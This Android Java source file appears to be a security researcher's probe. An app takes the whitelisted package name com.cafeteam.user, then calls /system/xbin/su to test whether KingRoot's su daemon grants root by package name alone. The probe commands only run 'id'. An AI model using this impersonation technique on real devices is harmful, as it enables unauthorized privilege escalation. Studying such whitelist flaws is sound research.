package com.cafeteam.user;

import android.app.Activity;
import android.graphics.Color;
import android.os.Bundle;
import android.util.Log;
import android.view.Gravity;
import android.widget.TextView;

import java.io.BufferedReader;
import java.io.InputStreamReader;

/**
 * 白名单假设验证（P52）：
 *
 * ku.sud 的 .data.rel.ro.local 指针表里有这么两组：
 *     com.kingroot.kinguser  ← 191240FCB048127DB9110D1B...
 *     com.cafeteam.user      ← C1333C795C2F8091653508F3...
 * 看起来是"可信调用者（包名 + 签名）"白名单。
 *
 * 其中 com.cafeteam.user 这个包名**当前没有被安装**（pm list packages 里没有），
 * 所以可以自己装一个同名包（不会撞 UID_CHANGED），
 * 再由这个 App 起一个进程去调 /system/xbin/su —— 这样 su 的 caller_uid 就是我们这个 App，
 * 如果守护进程按"包名（或 uid 对应的包）"查白名单，就有机会直接放行。
 */
public class CafeMain extends Activity {

    static final String TAG = "DSHCAFE";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        TextView tv = new TextView(this);
        tv.setTextColor(Color.BLACK);
        tv.setBackgroundColor(Color.WHITE);
        tv.setTextSize(20.0f);
        tv.setGravity(Gravity.CENTER);
        setContentView(tv);

        tv.setText("cafeteam 探针已启动\n正在试 su…");
        new Thread(new Runnable() {
            public void run() {
                final String out = execSu();
                Log.i(TAG, "su 结果:\n" + out);
                setTitleText(out);
            }
        }).start();
    }

    private void setTitleText(final String out) {
        runOnUiThread(new Runnable() {
            public void run() {
                TextView tv = new TextView(CafeMain.this);
                tv.setTextColor(Color.BLACK);
                tv.setBackgroundColor(Color.WHITE);
                tv.setTextSize(18.0f);
                tv.setText(out);
                setContentView(tv);
            }
        });
    }

    private String execSu() {
        StringBuilder sb = new StringBuilder();
        sb.append("uid=").append(android.os.Process.myUid()).append("\n");
        String[][] cmds = new String[][] {
                { "/system/xbin/su", "-c", "id" },
                { "/system/xbin/su", "0", "id" },
        };
        for (String[] c : cmds) {
            sb.append("$ ").append(join(c)).append("\n");
            try {
                Process p = Runtime.getRuntime().exec(c);
                BufferedReader br = new BufferedReader(new InputStreamReader(p.getInputStream()));
                String line;
                while ((line = br.readLine()) != null) {
                    sb.append(line).append("\n");
                }
                BufferedReader er = new BufferedReader(new InputStreamReader(p.getErrorStream()));
                while ((line = er.readLine()) != null) {
                    sb.append("[err] ").append(line).append("\n");
                }
                p.waitFor();
                sb.append("exit=").append(p.exitValue()).append("\n\n");
            } catch (Throwable t) {
                sb.append("异常: ").append(t).append("\n\n");
            }
        }
        return sb.toString();
    }

    private static String join(String[] a) {
        StringBuilder sb = new StringBuilder();
        for (String s : a) {
            sb.append(s).append(' ');
        }
        return sb.toString();
    }
}
